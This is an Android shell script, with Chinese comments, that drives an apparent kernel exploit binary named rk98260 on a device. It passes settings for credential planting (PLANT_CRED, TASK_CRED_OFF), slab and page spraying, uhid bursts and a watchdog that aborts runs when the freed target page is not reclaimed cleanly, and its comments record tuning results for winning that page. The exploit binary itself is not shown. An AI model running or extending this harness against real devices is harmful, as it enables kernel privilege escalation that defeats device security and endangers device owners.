#!/system/bin/sh
# cabB.sh —— cred 侧（act=2 / act=5 + 可选模块重试；PURITY_ABORT_INPROC 零 fork 闸；多 attempt skip）
# env（由 host 的 launch env 传入）：TAG, HELPER_ACT(默认2), HELPER_MOD_FIRST, HELPER_INIT_MODULE,
#   HELPER_KO, HELPER_MOD_RETRY_MS, HELPER_MOD_RETRY_GAP_MS, PURITY_MIN, ATTEMPTS,
#   PURITY_ABORT_INPROC_ENV, MR_TIMEOUT
cd /data/local/tmp/rk || exit 9
TAG=${TAG:-34}
# ★★★★★ 2026-12-18（§92）：`NO_REACTOR` 必须能**真正 unset**，不能靠置 0。
#   原因（C 语义，已实测）：`use_reactor = !getenv("NO_REACTOR")` —— getenv 只看
#   **有没有设**，不看值。`NO_REACTOR=0` 时 getenv 返回非空指针 "0" ⇒ !ptr == 0
#   ⇒ use_reactor **仍为 0** ⇒ reactor 被关、`uhid_open_n()` 不被调 ⇒ g_nuhfd 恒 0
#   ⇒ `mr_clone.c:4091` 的 uhid burst 段是死代码，`UHID_BURST_FORCE=1` 无从生效。
#   旧写法 `NO_REACTOR=${NO_REACTOR:-1}` 把变量**总是**传下去，所以永远关 reactor。
#   修法：`REACTOR_ON=1` ⇒ 不传 NO_REACTOR（真正 unset，reactor 才会起）；
#        否则默认 `NO_REACTOR=1`（保持历史行为，零回归）。
#   依据：`docs/98260/2026-11-08_复刻进展_时序与判据.md` §192「NO_REACTOR=1 时
#        ah/pipe 都是 miss（没抢到页）」。
if [ "${REACTOR_ON:-0}" = "1" ]; then NR_ENV=""; else NR_ENV="NO_REACTOR=1"; fi
PMIN=${PURITY_MIN:-32}
L=/data/local/tmp/rk/rk98260_${TAG}.log
H=/data/local/tmp/rk/rk98260_${TAG}_h.log
rm -f /data/local/tmp/rk/rk98260_${TAG}.done
trap 'touch /data/local/tmp/rk/rk98260_${TAG}.done' EXIT INT TERM HUP
rm -f "$L" "$H"
touch "$L" "$H"; chmod 666 "$L" "$H"
echo "TSTART $(date +%s.%N)" >> "$L"
ATTN=${ATTEMPTS:-1}
ASE_X=""
[ "${ATTN}" -gt 1 ] 2>/dev/null && ASE_X="$ASE_X PURITY_SKIP_INPROC=1"
[ -n "${PURITY_ABORT_INPROC_ENV:-}" ] && ASE_X="$ASE_X PURITY_ABORT_INPROC=1"
MOD_X=""
[ -n "${HELPER_MOD_FIRST:-}" ] && MOD_X="$MOD_X HELPER_MOD_FIRST=1"
[ -n "${HELPER_INIT_MODULE:-}" ] && MOD_X="$MOD_X HELPER_INIT_MODULE=1"
[ -n "${HELPER_KO:-}" ] && MOD_X="$MOD_X HELPER_KO=$HELPER_KO"
[ -n "${HELPER_MOD_RETRY_MS:-}" ] && MOD_X="$MOD_X HELPER_MOD_RETRY_MS=$HELPER_MOD_RETRY_MS"
[ -n "${HELPER_MOD_RETRY_GAP_MS:-}" ] && MOD_X="$MOD_X HELPER_MOD_RETRY_GAP_MS=$HELPER_MOD_RETRY_GAP_MS"
# ★ §94：LOCKER_DEBUG / LOCKER_WAIT_ARMED / LOCKER_STAGGER_US 透传（P27 白名单同族）
#   LOCKER_DEBUG 只在 mr_clone.c 的 getenv() 里出现，cabB.sh 全文没有 ${X:-} 形态
#   ⇒ ws5.sh 的自动派生扫不到 ⇒ 设了也不下发 ⇒ 静默跑成默认（本轮实测踩中）。
LD_X=""
[ -n "${LOCKER_DEBUG:-}" ] && LD_X="$LD_X LOCKER_DEBUG=$LOCKER_DEBUG"
[ -n "${LOCKER_WAIT_ARMED:-}" ] && LD_X="$LD_X LOCKER_WAIT_ARMED=$LOCKER_WAIT_ARMED"
[ -n "${LOCKER_WAIT_MS:-}" ] && LD_X="$LD_X LOCKER_WAIT_MS=$LOCKER_WAIT_MS"
[ -n "${LOCKER_STAGGER_US:-}" ] && LD_X="$LD_X LOCKER_STAGGER_US=$LOCKER_STAGGER_US"
LINGER_X=""
[ -n "${CHILD_LINGER_US:-}" ] && LINGER_X="CHILD_LINGER_US=$CHILD_LINGER_US"
env ${EXTRA_ENV:-} $ASE_X $MOD_X $LD_X $LINGER_X STREAM_ONLY=1 TPL_LOG=1 EXEC_TARGET=/data/local/tmp/rk/tiny LOCKER_MADV=1 NVMA=51200 \
NLOCK=16 SLAB_ROTATE=1 SLAB_MIN_MINE=$PMIN NO_SLAB_FALLBACK=1 ARM_SLAB=${ARM_SLAB:-0} ARM_N=${ARM_N:-3} TILE_ONLY_ARMED=${TILE_ONLY_ARMED:-1} MULTI_TILE=${MULTI_TILE:-1} \
PLANT_CRED=${PLANT_CRED:-1} PLANT_ALIAS=1 PLANT_BOTH_CRED=${PLANT_BOTH_CRED:-1} TASK_CRED_OFF=0x900 UHID_BURST_FORCE=${UHID_BURST_FORCE:-0} PLANT_SEC_BLOB=1 \
HELPER_TARGET=1 TASK_AT_HELPER=1 HELPER_DROP_UID=1 HELPER_WATCH=1 HELPER_ACT=${HELPER_ACT:-2} \
HELPER_LOG2=$H \
STREAM_WRITES=${STREAM_WRITES:-80} STREAM_ROUNDS=${STREAM_ROUNDS:-6} STREAM_MULTI_ROUND=${STREAM_MULTI_ROUND:-1} STREAM_ROUND_PAUSE_MS=${STREAM_ROUND_PAUSE_MS:-50} JUDGE_STRICT=${JUDGE_STRICT:-1} JUDGE_STRICT_LEVEL=${JUDGE_STRICT_LEVEL:-} JUDGE_FREEZE=${JUDGE_FREEZE:-1} TAIL_MB=${TAIL_MB:-8} \
EXPIRE_BASE=${EXPIRE_BASE:-3600} POLL_MS=30000 RING_KB=${RING_KB:-8192} WATCH_MS=0 POST_REAP_MS=0 \
JUDGE_SELFPROBE=${JUDGE_SELFPROBE:-0} JUDGE_RESCAN=${JUDGE_RESCAN:-0} NO_JUDGE_DIAG=${NO_JUDGE_DIAG:-1} NO_FILTER=1 NO_SELFTEST=1 NO_EARLY_EXIT=1 $NR_ENV NO_AIO=${NO_AIO:-1} NO_PKSPRAY=1 NO_PSPRAY=1 \
PCP_PROBE=${PCP_PROBE:-0} DUMP_FREE_FULL=${DUMP_FREE_FULL:-0} REAP_ON_MISS=${REAP_ON_MISS:-0} TRACE_SPRAY=${TRACE_SPRAY:-0} ALLOC_HIST=${ALLOC_HIST:-0} TRACE_LAG=${TRACE_LAG:-0} PCPINFO=${PCPINFO:-0} EXTFRAG=${EXTFRAG:-0} PCP_FLOOD=${PCP_FLOOD:-0} MOVSPRAY=${MOVSPRAY:-0} MOVSPRAY_MODE=${MOVSPRAY_MODE:-memfd} AHIST_AFTER_MOV=${AHIST_AFTER_MOV:-0} CPU_SAMPLE=${CPU_SAMPLE:-0} CPU_SAMPLE_N=${CPU_SAMPLE_N:-13} SBLING=${SBLING:-0} PC98260_CHURN_ROUNDS=${PC98260_CHURN_ROUNDS:-} PC98260_CHURN_PER_CPU=${PC98260_CHURN_PER_CPU:-} STREAM_WRITES_O=${STREAM_WRITES_O:-} \
NO_PIPE=1 NO_CREDW=1 NO_PTRW=1 \
timeout ${MR_TIMEOUT:-150} ./rk98260 --attempts ${ATTN:-1} --log "$L" >/dev/null 2>&1 &
TPID=$!
if [ -n "${PURITY_ABORT_INPROC_ENV:-}" ]; then
  wait $TPID 2>/dev/null; RC=$?
  echo "TEND $(date +%s.%N)" >> "$L"
  echo "rc=$RC" >> "$L"
  touch /data/local/tmp/rk/rk98260_${TAG}.done
  exit 0
fi
# ★★★★★ 2026-12-24（§176）：PMIN=0（关闭 purity 看门狗）⇒ **完全跳过守卫循环**，直接 wait。
#   旧写法只是让 kill 条件不成立，但循环仍每 0.3s fork grep/sed/tail 扫日志（每发几百个进程）
#   ⇒ 这些外来分配会**抢走刚被 free 的目标页**（P360–P371 实测：cap16 成功的 7 个 attempt
#   全部 foreign=[]；失败的 12 个里 7 个有 sh/grep/sed/tail 的外来 mm_page_alloc）。
#   `CAB_WATCHDOG=1` 可强制保留旧循环（对照用）。
if [ "${PMIN:-32}" = "0" ] && [ "${CAB_WATCHDOG:-0}" != "1" ]; then
  wait $TPID 2>/dev/null; RC=$?
else
while kill -0 $TPID 2>/dev/null; do
  if grep -q '\[node\] base=' "$L" 2>/dev/null; then
    blk=$(sed -n 's/.*\[node\] base=0x\([0-9a-f]*\).*/\1/p' "$L" | tail -1)
    mine=$(grep -a "blk=0x$blk " "$L" | sed -n 's/.*同块=\([0-9]*\)\/32.*/\1/p' | tail -1)
    if [ "${PMIN:-32}" != "0" ] && [ -n "$mine" ] && [ "$mine" != "32" ]; then
      kill -9 $TPID 2>/dev/null; echo "PURITY_ABORT 同块=$mine/32" >> "$L"; break
    fi
  fi
  sleep 0.3
done
wait $TPID 2>/dev/null; RC=$?
fi
echo "TEND $(date +%s.%N)" >> "$L"
echo "rc=$RC" >> "$L"
touch /data/local/tmp/rk/rk98260_${TAG}.done
